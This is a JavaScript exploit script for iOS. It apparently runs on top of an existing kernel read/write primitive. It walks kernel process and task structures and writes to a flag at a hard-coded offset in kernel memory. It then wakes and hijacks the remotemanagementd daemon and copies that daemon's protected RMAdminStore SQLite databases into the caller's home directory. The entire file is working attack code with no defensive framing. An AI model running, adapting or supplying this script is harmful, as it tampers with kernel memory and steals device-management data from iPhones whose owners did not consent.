function kraw(a){ return BigInt(lara.kread64('0x'+a.toString(16))); }
function norm(v){ if (typeof v === 'bigint') v='0x'+v.toString(16); return BigInt(lara.stripPtr(String(v))); }
function kptr(a){ return norm(kraw(a)); }
var out={};
out.sb=lara.rc.initSpringboard();
var flagAddr=null;
try {
  var my=lara.ownProc();
  var proc=BigInt(lara.stripPtr(my.proc));
  var ro=kptr(proc+24n), task=kptr(ro+8n), vm=kptr(task+40n);
  var first=kptr(vm);
  var textStart=kraw(first+16n);
  flagAddr=textStart+0x805140n;
  out.textStart='0x'+textStart.toString(16);
  out.flagAddr='0x'+flagAddr.toString(16);
  var before=lara.readBytes('0x'+flagAddr.toString(16),4);
  out.flagBefore=before;
  if (!(before[0]===0&&before[1]===0&&before[2]===0&&before[3]===0)) throw new Error('flag not zero');
  lara.writeBytes('0x'+flagAddr.toString(16), [1,0,0,0]);
  out.flagAfter=lara.readBytes('0x'+flagAddr.toString(16),4);
} catch(e){ out.flagErr=String(e); }

if (!out.flagErr) {
  try { if (!lara.procExists('remotemanagementd')) lara.notify('com.apple.remotemanagement.accountsChanged'); } catch(e){ out.notifyErr=String(e); }
  var up=false; for(var i=0;i<150;i++){ if(lara.procExists('remotemanagementd')){up=true;break;} lara.sleep(20); }
  out.up=up; out.pid=lara.pidOf('remotemanagementd');
  if (up) {
    try {
      out.slide=lara.sharedSlideInfo('remotemanagementd');
      out.daemon=lara.rc.initDaemon();
    } catch(e){ out.initErr=String(e); }
  }
  try { if(flagAddr!==null){ lara.writeBytes('0x'+flagAddr.toString(16), [0,0,0,0]); out.flagReset=lara.readBytes('0x'+flagAddr.toString(16),4); } } catch(e){ out.flagResetErr=String(e); }
  if (out.daemon && out.daemon.ok) {
    var base='/private/var/mobile/Library/Application Support/com.apple.remotemanagementd/';
    var home=lara.home();
    var names=['RMAdminStore-Local.sqlite','RMAdminStore-Local.sqlite-wal','RMAdminStore-Local.sqlite-shm','RMAdminStore-Local.sqlite-journal'];
    out.files={};
    for (var j=0;j<names.length;j++){
      var n=names[j], p=base+n, fi={};
      try { fi.exists=lara.rc.fileExists('remotemanagementd',p); } catch(e){ fi.existsErr=String(e); }
      if (fi.exists) {
        try {
          fi.size=lara.rc.fileSize('remotemanagementd',p);
          if (fi.size>0 && fi.size<=33554432) {
            var b64=lara.rc.readBase64('remotemanagementd',p,String(fi.size));
            var dest=home+'/rmdump_'+n;
            lara.writeFileBase64(dest, b64);
            fi.saved=dest; fi.savedBytes=fi.size;
            var back=lara.stat(dest); fi.savedSize=(back&&back.fmSize)||null;
          }
        } catch(e){ fi.readErr=String(e); }
      }
      out.files[n]=fi;
    }
  }
}
JSON.stringify(out);
